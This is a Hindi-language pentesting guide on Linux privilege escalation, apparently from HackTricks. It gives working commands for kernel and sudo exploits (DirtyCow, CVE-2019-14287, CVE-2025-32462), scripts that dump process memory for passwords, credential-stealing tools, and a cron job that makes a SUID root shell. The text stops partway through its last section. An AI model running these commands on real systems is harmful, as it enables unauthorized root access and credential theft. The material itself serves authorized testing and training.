# <span class="translation-source-anchor" id="linux-privilege-escalation"></span>लिनक्स विशेषाधिकार उन्नयन

{{#include ../../../banners/hacktricks-training.md}}

व्यापक पृष्ठभूमि और ऐतिहासिक गणना कार्यप्रवाहों के लिए, संदर्भों में सूचीबद्ध g0tmi1k, Payatu, SANS, LPE Workshop, Linux-Privilege-Escalation और linux-private-i संसाधनों की तुलना करें।<sup>[[5]](#references)[[6]](#references)[[7]](#references)[[10]](#references)[[11]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="system-information"></span>सिस्टम जानकारी

### <span class="translation-source-anchor" id="os-info"></span>ओएस की जानकारी

आइए, चल रहे ओएस के बारे में कुछ जानकारी हासिल करना शुरू करें

```bash
(cat /proc/version || uname -a ) 2>/dev/null
lsb_release -a 2>/dev/null # old, not by default on many systems
cat /etc/os-release 2>/dev/null # universal on modern systems
```

### पाथ

यदि **आपके पास `PATH`** वेरिएबल के किसी फ़ोल्डर में लिखने की अनुमति है, तो आप कुछ लाइब्रेरी या बाइनरी को हाईजैक कर सकते हैं:

```bash
echo $PATH
```

### <span class="translation-source-anchor" id="env-info"></span>एन्व जानकारी

क्या एन्वायरनमेंट वेरिएबल में कोई दिलचस्प जानकारी, पासवर्ड या एपीआई कुंजियाँ हैं?

```bash
(env || set) 2>/dev/null
```

### <span class="translation-source-anchor" id="kernel-exploits"></span>कर्नेल एक्सप्लॉइट

कर्नेल संस्करण जाँचें और देखें कि क्या विशेषाधिकार बढ़ाने के लिए कोई एक्सप्लॉइट इस्तेमाल किया जा सकता है

[Kernel/LPE/CVE अनुभाग](../../main-system-information/kernel-lpe-cves/README.md) में स्थानीय विशेषाधिकार उन्नयन के मामले और Binary Exploitation में लिनक्स कर्नेल पर विस्तृत लेखों के लिंक दिए गए हैं। किसी केस स्टडी को आज़माने से पहले प्रभावित बिल्ड और कॉन्फ़िगरेशन की पुष्टि करें।

```bash
cat /proc/version
uname -a
searchsploit "Linux Kernel"
```

असुरक्षित कर्नेल की एक अच्छी सूची और पहले से **कंपाइल किए गए एक्सप्लॉइट** यहाँ मिल सकते हैं: [https://github.com/lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits) और [exploitdb एक्सप्लॉइट](https://gitlab.com/exploit-database/exploitdb-bin-sploits)।<sup>[[12]](#references)</sup>\
कुछ **कंपाइल किए गए एक्सप्लॉइट** पाने के लिए अन्य साइटें: [https://github.com/bwbwbwbw/linux-exploit-binaries](https://github.com/bwbwbwbw/linux-exploit-binaries), [https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack](https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack)

उस वेबसाइट से कर्नेल के सभी असुरक्षित संस्करण निकालने के लिए आप यह कर सकते हैं:

```bash
curl https://raw.githubusercontent.com/lucyoa/kernel-exploits/master/README.md 2>/dev/null | grep "Kernels: " | cut -d ":" -f 2 | cut -d "<" -f 1 | tr -d "," | tr ' ' '\n' | grep -v "^\d\.\d$" | sort -u -r | tr '\n' ' '
```

कर्नेल एक्सप्लॉइट खोजने में मददगार टूल:

[linux-exploit-suggester.sh](https://github.com/mzet-/linux-exploit-suggester)\
[linux-exploit-suggester2.pl](https://github.com/jondonas/linux-exploit-suggester-2)\
[linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py) (पीड़ित मशीन के अंदर चलाएँ; यह केवल कर्नेल 2.x के एक्सप्लॉइट जाँचता है)

हमेशा **Google पर कर्नेल संस्करण खोजें**; हो सकता है कि आपके कर्नेल संस्करण का उल्लेख किसी कर्नेल एक्सप्लॉइट में हो, जिससे आप सुनिश्चित कर सकें कि वह एक्सप्लॉइट मान्य है।

कर्नेल एक्सप्लॉइट की अतिरिक्त तकनीकें:

{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/adreno-a7xx-sds-rb-priv-bypass-gpu-smmu-kernel-rw.md
{{#endref}}
{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/arm64-static-linear-map-kaslr-bypass.md
{{#endref}}

### CVE-2016-5195 (DirtyCow)

लिनक्स विशेषाधिकार उन्नयन - Linux Kernel <= 3.19.0-73.8

```bash
# make dirtycow stable
echo 0 > /proc/sys/vm/dirty_writeback_centisecs
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs
https://github.com/evait-security/ClickNRoot/blob/master/1/exploit.c
```

### <span class="translation-source-anchor" id="sudo-version"></span>Sudo संस्करण

इनमें दिखाई देने वाले असुरक्षित sudo संस्करणों के आधार पर:

```bash
searchsploit sudo
```

आप इस grep का उपयोग करके जाँच सकते हैं कि sudo का संस्करण असुरक्षित है या नहीं।

```bash
sudo -V | grep "Sudo ver" | grep "1\.[01234567]\.[0-9]\+\|1\.8\.1[0-9]\*\|1\.8\.2[01234567]"
```

### <span class="translation-source-anchor" id="sudo--1917p1"></span>Sudo < 1.9.17p1 से कम

अपस्ट्रीम sudo **1.9.14 से 1.9.17 तक** के संस्करणों में, बिना विशेषाधिकार वाले स्थानीय उपयोगकर्ता `--chroot` विकल्प के ज़रिए रूट विशेषाधिकार प्राप्त कर सकते हैं, जब sudo किसी उपयोगकर्ता-नियंत्रित डायरेक्टरी से `/etc/nsswitch.conf` लोड करता है; अपस्ट्रीम ने इसे **1.9.17p1** में ठीक किया। प्रासंगिक पाथ में मौजूद हर निष्पादन योग्य root-setuid sudo बाइनरी की जाँच करें, क्योंकि `sudo -V` केवल `PATH` से चुनी गई बाइनरी की जानकारी देता है। वितरण पैकेज अपस्ट्रीम संस्करण स्ट्रिंग बदले बिना भी सुधार को बैकपोर्ट कर सकते हैं, इसलिए विक्रेता के पैकेज की स्थिति भी जाँचें। [sudo अनुरक्षक की सुरक्षा सूचना](https://www.openwall.com/lists/oss-security/2025/06/30/3) देखें।<sup>[[28]](#references)[[29]](#references)</sup>

इस [कमज़ोरी](https://nvd.nist.gov/vuln/detail/CVE-2025-32463) का फायदा उठाने के लिए यहाँ एक [PoC](https://github.com/pr0v3rbs/CVE-2025-32463_chwoot) है। एक्सप्लॉइट चलाने से पहले सुनिश्चित करें कि आपका `sudo` संस्करण असुरक्षित है और उसमें `chroot` सुविधा समर्थित है।  

अधिक जानकारी के लिए, मूल [कमज़ोरी संबंधी सुरक्षा सूचना](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/) देखें।<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="sudo-host-based-rules-bypass-cve-2025-32462"></span>sudo के होस्ट-आधारित नियमों को बायपास करना (CVE-2025-32462)

अपस्ट्रीम sudo **1.8.8 से 1.9.17 तक** के संस्करण `sudo -h <host>` से मिली **उपयोगकर्ता-प्रदत्त होस्टनेम** के आधार पर होस्ट-आधारित sudoers नियमों का मूल्यांकन कर सकते हैं, न कि **वास्तविक होस्टनेम** के आधार पर; अपस्ट्रीम ने इसे **1.9.17p1** में ठीक किया। चुने गए होस्ट पर उपयोगकर्ता के पास मेल खाने वाली sudoers प्रविष्टि फिर भी होनी चाहिए। विक्रेता के बैकपोर्ट और sudo की वैकल्पिक बाइनरी के साथ-साथ स्थानीय नीति की भी समीक्षा करें। [sudo अनुरक्षक की सुरक्षा सूचना](https://www.openwall.com/lists/oss-security/2025/06/30/2) देखें।<sup>[[29]](#references)</sup>

Requirements:
- असुरक्षित sudo संस्करण
- होस्ट-विशिष्ट sudoers नियम (होस्ट न तो वर्तमान होस्टनेम है और न ही `ALL`)

sudoers पैटर्न का उदाहरण:

```
Host_Alias     SERVERS = devbox, prodbox
Host_Alias     PROD    = prodbox
alice          SERVERS, !PROD = NOPASSWD:ALL
```

अनुमत होस्ट की पहचान छद्म रूप से बताकर एक्सप्लॉइट करें:

```bash
sudo -h devbox id
sudo -h devbox -i
```

यदि चुने गए नाम का रिज़ॉल्यूशन अटकता है, तो जाँचें कि होस्ट पर उस नाम का रिज़ॉल्यूशन कैसे होता है। किसी लॉग या कॉन्फ़िगरेशन फ़ाइल में नाम दिखने भर से वह रिज़ॉल्वेबल नहीं हो जाता, और `/etc/hosts` में बदलाव करने के लिए आम तौर पर विशेषाधिकार प्राप्त लेखन-पहुँच आवश्यक होती है।

#### <span class="translation-source-anchor" id="sudo--v1828"></span>sudo < v1.8.28 से कम

इस [अपस्ट्रीम Runas UID बायपास](https://ubuntu.com/security/CVE-2019-14287) के लिए एक प्रभावी sudo नियम आवश्यक है, जो रूट को छोड़कर `ALL` उपयोगकर्ताओं के रूप में कोई कमांड चलाने की अनुमति देता हो, जैसे `(ALL, !root) /bin/bash`। कॉलर को उस नियम का उपयोग करने की अनुमति भी होनी चाहिए, जिसमें प्रमाणीकरण की कोई भी आवश्यकता शामिल है। इंस्टॉल किए गए पैकेज की सुरक्षा सूचना जाँचें: विक्रेताओं ने उन रिलीज़ में भी सुधार बैकपोर्ट किया है जिनका प्रदर्शित अपस्ट्रीम संस्करण अब भी 1.8.28 से कम है। केवल `!root` नियम या पुराना संस्करण होना, जोखिम की पुष्टि नहीं करता। निष्क्रिय एन्यूमरेशन के दौरान विशेषाधिकार-युक्त कमांड का परीक्षण न करें।

```
sudo -u#-1 /bin/bash
```

### <span class="translation-source-anchor" id="dmesg-signature-verification-failed"></span>Dmesg हस्ताक्षर सत्यापन विफल हुआ

**HTB के smasher2 बॉक्स** में **उदाहरण** देखें कि इस भेद्यता का फायदा कैसे उठाया जा सकता है

```bash
dmesg 2>/dev/null | grep "signature"
```

### <span class="translation-source-anchor" id="more-system-enumeration"></span>सिस्टम की और जानकारी जुटाएँ

```bash
date 2>/dev/null #Date
(df -h || lsblk) #System stats
lscpu #CPU info
lpstat -a 2>/dev/null #Printers info
```

## <span class="translation-source-anchor" id="enumerate-possible-defenses"></span>संभावित सुरक्षा उपायों की जानकारी जुटाएँ

### AppArmor

```bash
if [ `which aa-status 2>/dev/null` ]; then
    aa-status
  elif [ `which apparmor_status 2>/dev/null` ]; then
    apparmor_status
  elif [ `ls -d /etc/apparmor* 2>/dev/null` ]; then
    ls -d /etc/apparmor*
  else
    echo "Not found AppArmor"
fi
```

### Grsecurity

```bash
((uname -r | grep "\-grsec" >/dev/null 2>&1 || grep "grsecurity" /etc/sysctl.conf >/dev/null 2>&1) && echo "Yes" || echo "Not found grsecurity")
```

### PaX

```bash
(which paxctl-ng paxctl >/dev/null 2>&1 && echo "Yes" || echo "Not found PaX")
```

### Execshield

```bash
(grep "exec-shield" /etc/sysctl.conf || echo "Not found Execshield")
```

### SElinux

```bash
 (sestatus 2>/dev/null || echo "Not found sestatus")
```

### ASLR

```bash
cat /proc/sys/kernel/randomize_va_space 2>/dev/null
#If 0, not enabled
```

## <span class="translation-source-anchor" id="container-breakout"></span>कंटेनर से बाहर निकलना

यदि आप किसी कंटेनर के भीतर हैं, तो पहले कंटेनर सुरक्षा वाला निम्नलिखित अनुभाग देखें और फिर रनटाइम-विशिष्ट दुरुपयोग वाले पृष्ठों पर जाएँ:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="drives"></span>ड्राइव

जाँचें कि **क्या माउंट किया गया है और क्या अनमाउंट**, कहाँ और क्यों। अगर कुछ अनमाउंट है, तो आप उसे माउंट करके निजी जानकारी खोज सकते हैं

```bash
ls /dev 2>/dev/null | grep -i "sd"
cat /etc/fstab 2>/dev/null | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null
#Check if credentials in fstab
grep -E "(user|username|login|pass|password|pw|credentials)[=:]" /etc/fstab /etc/mtab 2>/dev/null
```

## <span class="translation-source-anchor" id="useful-software"></span>उपयोगी सॉफ़्टवेयर

उपयोगी बाइनरी की जानकारी जुटाएँ

```bash
which nmap aws nc ncat netcat nc.traditional wget curl ping gcc g++ make gdb base64 socat python python2 python3 python2.7 python2.6 python3.6 python3.7 perl php ruby xterm doas sudo fetch docker lxc ctr runc rkt kubectl 2>/dev/null
```

यह भी जाँचें कि **कोई कंपाइलर इंस्टॉल है या नहीं**। यह तब उपयोगी होता है, जब आपको किसी कर्नेल एक्सप्लॉइट का इस्तेमाल करना हो, क्योंकि इसे उसी मशीन पर कंपाइल करने की सलाह दी जाती है जहाँ आप इसका उपयोग करने वाले हैं (या किसी समान मशीन पर)

```bash
(dpkg --list 2>/dev/null | grep "compiler" | grep -v "decompiler\|lib" 2>/dev/null || yum list installed 'gcc*' 2>/dev/null | grep gcc 2>/dev/null; which gcc g++ 2>/dev/null || locate -r "/gcc[0-9\.-]\+$" 2>/dev/null | grep -v "/doc/")
```

### <span class="translation-source-anchor" id="vulnerable-software-installed"></span>कमज़ोरियों वाला इंस्टॉल किया गया सॉफ़्टवेयर

**इंस्टॉल किए गए पैकेजों और सेवाओं के संस्करण** जाँचें। हो सकता है कि Nagios का कोई पुराना संस्करण हो (उदाहरण के लिए), जिसका फायदा उठाकर विशेषाधिकार बढ़ाए जा सकते हों…\
अधिक संदिग्ध इंस्टॉल किए गए सॉफ़्टवेयर के संस्करण को हाथ से जाँचने की सलाह दी जाती है।

```bash
dpkg -l #Debian
rpm -qa #Centos
```

अगर आपके पास मशीन का SSH एक्सेस है, तो आप मशीन के भीतर इंस्टॉल किए गए पुराने और कमज़ोर सॉफ़्टवेयर की जाँच के लिए **openVAS** का भी उपयोग कर सकते हैं।

> [!NOTE] > _ध्यान दें कि ये कमांड बहुत सारी जानकारी दिखाएँगे, जिसका अधिकांश हिस्सा बेकार होगा। इसलिए OpenVAS या इसी तरह के कुछ एप्लिकेशन इस्तेमाल करने की सलाह दी जाती है, जो जाँचेंगे कि इंस्टॉल किए गए किसी सॉफ़्टवेयर का संस्करण ज्ञात एक्सप्लॉइट के प्रति कमज़ोर है या नहीं_

## <span class="translation-source-anchor" id="processes"></span>प्रोसेस

देखें कि **कौन-से प्रोसेस** चल रहे हैं और जाँचें कि क्या किसी प्रोसेस के पास **उसकी ज़रूरत से ज़्यादा विशेषाधिकार** हैं (हो सकता है कि Tomcat रूट के रूप में चल रहा हो?)

```bash
ps aux
ps -ef
top -n 1
```

हमेशा जाँचें कि क्या कोई [**electron/cef/chromium डीबगर** चल रहा है; विशेषाधिकार बढ़ाने के लिए उसका दुरुपयोग किया जा सकता है](../../software-information/electron-cef-chromium-debugger-abuse.md)। **Linpeas** प्रोसेस की कमांड लाइन में `--inspect` पैरामीटर की जाँच करके इनका पता लगाता है।\
साथ ही **प्रोसेस बाइनरी पर अपने विशेषाधिकार जाँचें**; शायद आप किसी दूसरे की फ़ाइल को ओवरराइट कर सकें।

### <span class="translation-source-anchor" id="cross-user-parent-child-chains"></span>अलग-अलग उपयोगकर्ताओं के बीच पैरेंट-चाइल्ड चेन

अपने पैरेंट से **अलग उपयोगकर्ता** के रूप में चलने वाली चाइल्ड प्रोसेस अपने-आप में दुर्भावनापूर्ण नहीं होती, लेकिन यह एक उपयोगी **जाँच संकेत** है। कुछ बदलाव अपेक्षित होते हैं (`root` द्वारा सर्विस उपयोगकर्ता शुरू करना, लॉगिन मैनेजर द्वारा सेशन प्रोसेस बनाना), लेकिन असामान्य चेन रैपर, डिबग हेल्पर, स्थायित्व, या रनटाइम की कमज़ोर ट्रस्ट सीमाओं का पता लगा सकती हैं।

त्वरित समीक्षा:

```bash
ps -eo pid,ppid,user,comm,args --sort=ppid
pstree -alp
```

अगर आपको कोई चौंकाने वाली चेन दिखे, तो पैरेंट की कमांड लाइन और उसके व्यवहार को प्रभावित करने वाली सभी फ़ाइलों की जाँच करें (`config`, `EnvironmentFile`, हेल्पर स्क्रिप्ट, कार्यशील डायरेक्टरी, लिखने योग्य आर्ग्युमेंट)। विशेषाधिकार बढ़ाने के कई वास्तविक तरीकों में चाइल्ड स्वयं लिखने योग्य नहीं थी, लेकिन **पैरेंट द्वारा नियंत्रित कॉन्फ़िगरेशन** या हेल्पर चेन ऐसा था।

### <span class="translation-source-anchor" id="deleted-executables-and-deleted-open-files"></span>हटाए गए एक्ज़िक्यूटेबल और खुली हुई हटाई गई फ़ाइलें

रनटाइम आर्टिफ़ैक्ट अक्सर **हटाए जाने के बाद भी** सुलभ रहते हैं। यह विशेषाधिकार बढ़ाने और ऐसी प्रोसेस से सबूत वापस पाने, जिसके पास पहले से संवेदनशील फ़ाइलें खुली हों, दोनों के लिए उपयोगी है।

हटाए गए एक्ज़िक्यूटेबल खोजें:

```bash
pid=<PID>
ls -l /proc/$pid/exe
readlink /proc/$pid/exe
tr '\0' ' ' </proc/$pid/cmdline; echo
```

अगर `/proc/<PID>/exe` में `(deleted)` दिखता है, तो प्रोसेस अब भी मेमोरी से पुरानी बाइनरी इमेज चला रही है। यह जाँच करने का एक मज़बूत संकेत है, क्योंकि:

- हटाए गए एक्ज़िक्यूटेबल में दिलचस्प स्ट्रिंग या क्रेडेंशियल हो सकते हैं
- चल रही प्रोसेस अब भी उपयोगी फ़ाइल डिस्क्रिप्टर उपलब्ध करा सकती है
- हटाई गई विशेषाधिकार-प्राप्त बाइनरी हाल की छेड़छाड़ या सफ़ाई की कोशिश का संकेत हो सकती है

सभी जगह खुली हुई हटाई गई फ़ाइलें इकट्ठा करें:

```bash
lsof +L1
```

अगर आपको कोई दिलचस्प डिस्क्रिप्टर मिले, तो उसे सीधे पुनर्प्राप्त करें:

```bash
ls -l /proc/<PID>/fd
cat /proc/<PID>/fd/<FD>
```

यह खास तौर पर तब उपयोगी है, जब किसी प्रोसेस में अब भी हटाया गया सीक्रेट, स्क्रिप्ट, डेटाबेस एक्सपोर्ट या फ़्लैग फ़ाइल खुली हो।

### <span class="translation-source-anchor" id="process-monitoring"></span>प्रोसेस मॉनिटरिंग

आप प्रोसेस मॉनिटर करने के लिए [**pspy**](https://github.com/DominicBreuker/pspy) जैसे टूल इस्तेमाल कर सकते हैं। बार-बार चल रही या ज़रूरी शर्तें पूरी होने पर चलने वाली कमज़ोर प्रोसेस की पहचान करने में यह बहुत उपयोगी हो सकता है।

#### <span class="translation-source-anchor" id="linux-procmon-under-sudo"></span>sudo के तहत Linux ProcMon

[Linux के लिए ProcMon](https://github.com/microsoft/ProcMon-for-Linux) चुनी हुई प्रोसेस और सिस्टम कॉल को ट्रेस करके SQLite ट्रेस सहेज सकता है। अगर `sudo -l` बिना किसी पाबंदी के रूट-विशेषाधिकार वाला `procmon` कमांड चलाने की अनुमति देता है, तो विचार करें कि क्या यह किसी अन्य उपयोगकर्ता की प्रोसेस के इनपुट या आउटपुट पर नज़र रख सकता है। यह अनुमति केवल आगे की समीक्षा का संकेत है: ट्रेसर का समर्थन, प्रभावी नीति और उपयुक्त प्रोसेस की गतिविधि—ये सभी मायने रखते हैं। ट्रेस फ़ाइलों में गोपनीय जानकारी हो सकती है, इसलिए अधिकृत एक्सपोर्ट की सावधानी से जाँच करें और असंबंधित प्रोसेस इकट्ठा करने से बचें।

### <span class="translation-source-anchor" id="process-memory"></span>प्रोसेस मेमोरी

कुछ सेवाएँ **मेमोरी के भीतर क्रेडेंशियल सादे टेक्स्ट में सहेजती हैं**।\
आमतौर पर, दूसरे उपयोगकर्ताओं की प्रक्रियाओं की मेमोरी पढ़ने के लिए आपको **रूट विशेषाधिकारों** की आवश्यकता होगी। इसलिए यह आम तौर पर तब अधिक उपयोगी होता है, जब आपके पास पहले से रूट विशेषाधिकार हों और आप अन्य क्रेडेंशियल खोजना चाहते हों।\
हालाँकि, याद रखें कि **एक सामान्य उपयोगकर्ता के रूप में आप अपनी प्रक्रियाओं की मेमोरी पढ़ सकते हैं**।

> [!WARNING]
> ध्यान दें कि आजकल अधिकांश मशीनों पर **डिफ़ॉल्ट रूप से ptrace की अनुमति नहीं होती** , जिसका अर्थ है कि आप अपने ऐसे दूसरे प्रोसेस की मेमोरी डंप नहीं कर सकते जिनके लिए आपके पास विशेषाधिकार नहीं हैं।
>
> फ़ाइल _**/proc/sys/kernel/yama/ptrace_scope**_ ptrace की पहुँच को नियंत्रित करती है:
>
> - **kernel.yama.ptrace_scope = 0**: सभी प्रक्रियाओं को डीबग किया जा सकता है, बशर्ते उनका UID समान हो। ptrace पहले इसी तरह काम करता था।
> - **kernel.yama.ptrace_scope = 1**: केवल पैरेंट प्रोसेस को डीबग किया जा सकता है।
> - **kernel.yama.ptrace_scope = 2**: केवल व्यवस्थापक ptrace का उपयोग कर सकता है, क्योंकि इसके लिए CAP_SYS_PTRACE क्षमता आवश्यक है।
> - **kernel.yama.ptrace_scope = 3**: ptrace से किसी भी प्रक्रिया को ट्रेस नहीं किया जा सकता। इसे सेट करने के बाद ptrace को फिर से सक्षम करने के लिए सिस्टम रीबूट करना होगा।

एक ही UID वाली प्रक्रिया, जो कुछ समय के लिए पासवर्ड वॉल्ट को अनलॉक करती है, एक अलग क्रेडेंशियल सीमा हो सकती है। जब ट्रेसिंग की अनुमति हो, तो सक्रिय और डंप की जा सकने वाली प्रक्रिया अपने इनपुट सिस्टम कॉल या मेमोरी के ज़रिए वॉल्ट का पासवर्ड उजागर कर सकती है, भले ही एन्क्रिप्ट की गई वॉल्ट फ़ाइल सुरक्षित बनी रहे। `ptrace_scope=0` केवल एक पूर्वशर्त है: समान क्रेडेंशियल, लक्ष्य प्रक्रिया की डंप-योग्यता, अन्य Linux सुरक्षा मॉड्यूल और प्रक्रिया का जीवनकाल भी मायने रखते हैं। वॉल्ट में मौजूद किसी प्रविष्टि का Unix रूट लॉगिन के रूप में उपयोग किया जा सकता है या नहीं, इसकी जाँच के लिए क्रेडेंशियल का दोबारा उपयोग अलग से जाँचना होगा। नियमित गणना में नीति और संभावित प्रक्रिया या वॉल्ट पथों की जानकारी दें, इनपुट कैप्चर न करें और गोपनीय जानकारी न दिखाएँ। [कर्नेल के Yama दस्तावेज़](https://cdn.kernel.org/doc/html/latest/admin-guide/LSM/Yama.html) और [ptrace पहुँच जाँच](https://man7.org/linux/man-pages/man2/ptrace.2.html) देखें।

#### GDB

उदाहरण के लिए, यदि आपको किसी FTP सेवा की मेमोरी तक पहुँच है, तो आप हीप प्राप्त कर सकते हैं और उसमें क्रेडेंशियल खोज सकते हैं।

```bash
gdb -p <FTP_PROCESS_PID>
(gdb) info proc mappings
(gdb) q
(gdb) dump memory /tmp/mem_ftp <START_HEAD> <END_HEAD>
(gdb) q
strings /tmp/mem_ftp #User and password
```

#### <span class="translation-source-anchor" id="gdb-script"></span>GDB स्क्रिप्ट

```bash:dump-memory.sh
#!/bin/bash
#./dump-memory.sh <PID>
grep rw-p /proc/$1/maps \
    | sed -n 's/^\([0-9a-f]*\)-\([0-9a-f]*\) .*$/\1 \2/p' \
    | while read start stop; do \
    gdb --batch --pid $1 -ex \
    "dump memory $1-$start-$stop.dump 0x$start 0x$stop"; \
done
```

#### <span class="translation-source-anchor" id="procpidmaps--procpidmem"></span>/proc/$pid/maps और /proc/$pid/mem

किसी दिए गए प्रोसेस ID के लिए, **maps दिखाता है कि उस प्रोसेस के वर्चुअल पता स्थान में मेमोरी कैसे मैप की गई है** ; यह **मैप किए गए हर क्षेत्र की अनुमतियाँ** भी दिखाता है। **mem** छद्म फ़ाइल **प्रक्रिया की मेमोरी को सीधे उजागर करती है**। **maps** फ़ाइल से हमें पता चलता है कि **कौन-से मेमोरी क्षेत्र पढ़े जा सकते हैं** और उनके ऑफ़सेट क्या हैं। इस जानकारी का उपयोग करके हम **mem फ़ाइल में वांछित स्थान तक पहुँचते हैं और सभी पठनीय क्षेत्रों को एक फ़ाइल में डंप करते हैं**।

```bash
procdump()
(
    cat /proc/$1/maps | grep -Fv ".so" | grep " 0 " | awk '{print $1}' | ( IFS="-"
    while read a b; do
        dd if=/proc/$1/mem bs=$( getconf PAGESIZE ) iflag=skip_bytes,count_bytes \
           skip=$(( 0x$a )) count=$(( 0x$b - 0x$a )) of="$1_mem_$a.bin"
    done )
    cat $1*.bin > $1.dump
    rm $1*.bin
)
```

#### /dev/mem

`/dev/mem` सिस्टम की **भौतिक** मेमोरी तक पहुँच देता है, वर्चुअल मेमोरी तक नहीं। कर्नेल के वर्चुअल एड्रेस स्पेस को /dev/kmem का उपयोग करके एक्सेस किया जा सकता है।\
आमतौर पर, `/dev/mem` केवल **root** और **kmem** समूह द्वारा पढ़ा जा सकता है।

```
strings /dev/mem -n10 | grep -i PASS
```

### <span class="translation-source-anchor" id="procdump-for-linux"></span>Linux के लिए ProcDump

ProcDump, Windows के Sysinternals टूल्स सुइट के क्लासिक ProcDump टूल का Linux संस्करण है। इसे [https://github.com/Sysinternals/ProcDump-for-Linux](https://github.com/Sysinternals/ProcDump-for-Linux) से प्राप्त करें।

```
procdump -p 1714

ProcDump v1.2 - Sysinternals process dump utility
Copyright (C) 2020 Microsoft Corporation. All rights reserved. Licensed under the MIT license.
Mark Russinovich, Mario Hewardt, John Salem, Javid Habibi
Monitors a process and writes a dump file when the process meets the
specified criteria.

Process:		sleep (1714)
CPU Threshold:		n/a
Commit Threshold:	n/a
Thread Threshold:		n/a
File descriptor Threshold:		n/a
Signal:		n/a
Polling interval (ms):	1000
Threshold (s):	10
Number of Dumps:	1
Output directory for core dumps:	.

Press Ctrl-C to end monitoring without terminating the process.

[20:20:58 - WARN]: Procdump not running with elevated credentials. If your uid does not match the uid of the target process procdump will not be able to capture memory dumps
[20:20:58 - INFO]: Timed:
[20:21:00 - INFO]: Core dump 0 generated: ./sleep_time_2021-11-03_20:20:58.1714
```

### <span class="translation-source-anchor" id="tools"></span>टूल

किसी प्रोसेस की मेमोरी डंप करने के लिए आप इसका उपयोग कर सकते हैं:

- [**https://github.com/Sysinternals/ProcDump-for-Linux**](https://github.com/Sysinternals/ProcDump-for-Linux)
- [**https://github.com/hajzer/bash-memory-dump**](https://github.com/hajzer/bash-memory-dump) (root) - \_आप root की आवश्यकता को मैन्युअल रूप से हटा सकते हैं और अपने स्वामित्व वाली प्रोसेस को डंप कर सकते हैं
- [**https://www.delaat.net/rp/2016-2017/p97/report.pdf**](https://www.delaat.net/rp/2016-2017/p97/report.pdf) से स्क्रिप्ट A.5 (root आवश्यक है)

### <span class="translation-source-anchor" id="credentials-from-process-memory"></span>प्रोसेस मेमोरी से क्रेडेंशियल

#### <span class="translation-source-anchor" id="manual-example"></span>मैन्युअल उदाहरण

यदि आपको पता चलता है कि ऑथेंटिकेटर प्रोसेस चल रही है:

```bash
ps -ef | grep "authenticator"
root      2027  2025  0 11:46 ?        00:00:00 authenticator
```

आप प्रोसेस को डंप कर सकते हैं (प्रोसेस की मेमोरी डंप करने के अलग-अलग तरीके जानने के लिए पिछले अनुभाग देखें) और मेमोरी में क्रेडेंशियल खोज सकते हैं:

```bash
./dump-memory.sh 2027
strings *.dump | grep -i password
```

#### <span class="translation-source-anchor" id="mimipenguin"></span>मिमिपेंगुइन

टूल [**https://github.com/huntergregal/mimipenguin**](https://github.com/huntergregal/mimipenguin) मेमोरी से **सादा पाठ वाले क्रेडेंशियल चुराएगा** और कुछ **प्रसिद्ध फ़ाइलों** से भी। ठीक से काम करने के लिए इसे root विशेषाधिकारों की आवश्यकता होती है।

| विशेषता                                           | प्रोसेस का नाम         |
| ------------------------------------------------- | -------------------- |
| GDM पासवर्ड (Kali डेस्कटॉप, Debian डेस्कटॉप)       | जीडीएम-पासवर्ड         |
| Gnome Keyring (Ubuntu डेस्कटॉप, ArchLinux डेस्कटॉप) | गनोम-कीरिंग-डेमन |
| LightDM (Ubuntu डेस्कटॉप)                          | लाइटडीएम              |
| VSFTPd (सक्रिय FTP कनेक्शन)                   | वीएसएफटीपीडी               |
| Apache2 (सक्रिय HTTP बेसिक ऑथ सत्र)         | apache2              |
| OpenSSH (सक्रिय SSH सत्र – Sudo उपयोग)        | sshd:                |

#### <span class="translation-source-anchor" id="search-regexestruffleproc"></span>रेगेक्स खोजें/[truffleproc](https://github.com/controlplaneio/truffleproc)

```bash
# un truffleproc.sh against your current Bash shell (e.g. $$)
./truffleproc.sh $$
# coredumping pid 6174
Reading symbols from od...
Reading symbols from /usr/lib/systemd/systemd...
Reading symbols from /lib/systemd/libsystemd-shared-247.so...
Reading symbols from /lib/x86_64-linux-gnu/librt.so.1...
[...]
# extracting strings to /tmp/tmp.o6HV0Pl3fe
# finding secrets
# results in /tmp/tmp.o6HV0Pl3fe/results.txt
```

## <span class="translation-source-anchor" id="scheduledcron-jobs"></span>निर्धारित/Cron जॉब

### <span class="translation-source-anchor" id="crontab-ui-alseambusher-running-as-root--web-based-scheduler-privesc"></span>Crontab UI (alseambusher) रूट के रूप में चल रहा है – वेब-आधारित शेड्यूलर के ज़रिए प्रिविलेज एस्केलेशन

अगर कोई वेब “Crontab UI” पैनल (alseambusher/crontab-ui) रूट के रूप में चलता है और केवल लूपबैक से जुड़ा है, तो भी आप SSH लोकल पोर्ट-फ़ॉरवर्डिंग के ज़रिए उस तक पहुँच सकते हैं और विशेषाधिकार-प्राप्त जॉब बनाकर अपने विशेषाधिकार बढ़ा सकते हैं।<sup>[[1]](#references)[[4]](#references)</sup>

सामान्य प्रक्रिया
- लूपबैक-केवल पोर्ट (जैसे, 127.0.0.1:8000) और बेसिक-ऑथ क्षेत्र का पता `ss -ntlp` / `curl -v localhost:8000` से लगाएँ
- ऑपरेशनल आर्टिफ़ैक्ट में क्रेडेंशियल खोजें:
  - बैकअप/स्क्रिप्ट जिनमें `zip -P <password>`
  - `Environment="BASIC_AUTH_USER=..."`, `Environment="BASIC_AUTH_PWD=..."` दिखाने वाली systemd यूनिट
- टनल बनाएँ और लॉगिन करें:
```bash
ssh -L 9001:localhost:8000 user@target
# browse http://localhost:9001 and authenticate
```
- उच्च विशेषाधिकार वाला जॉब बनाएँ और उसे तुरंत चलाएँ (SUID शेल बनाएगा):
```bash
# Name: escalate
# Command:
cp /bin/bash /tmp/rootshell && chmod 6777 /tmp/rootshell
```
- इसका उपयोग करें:
```bash
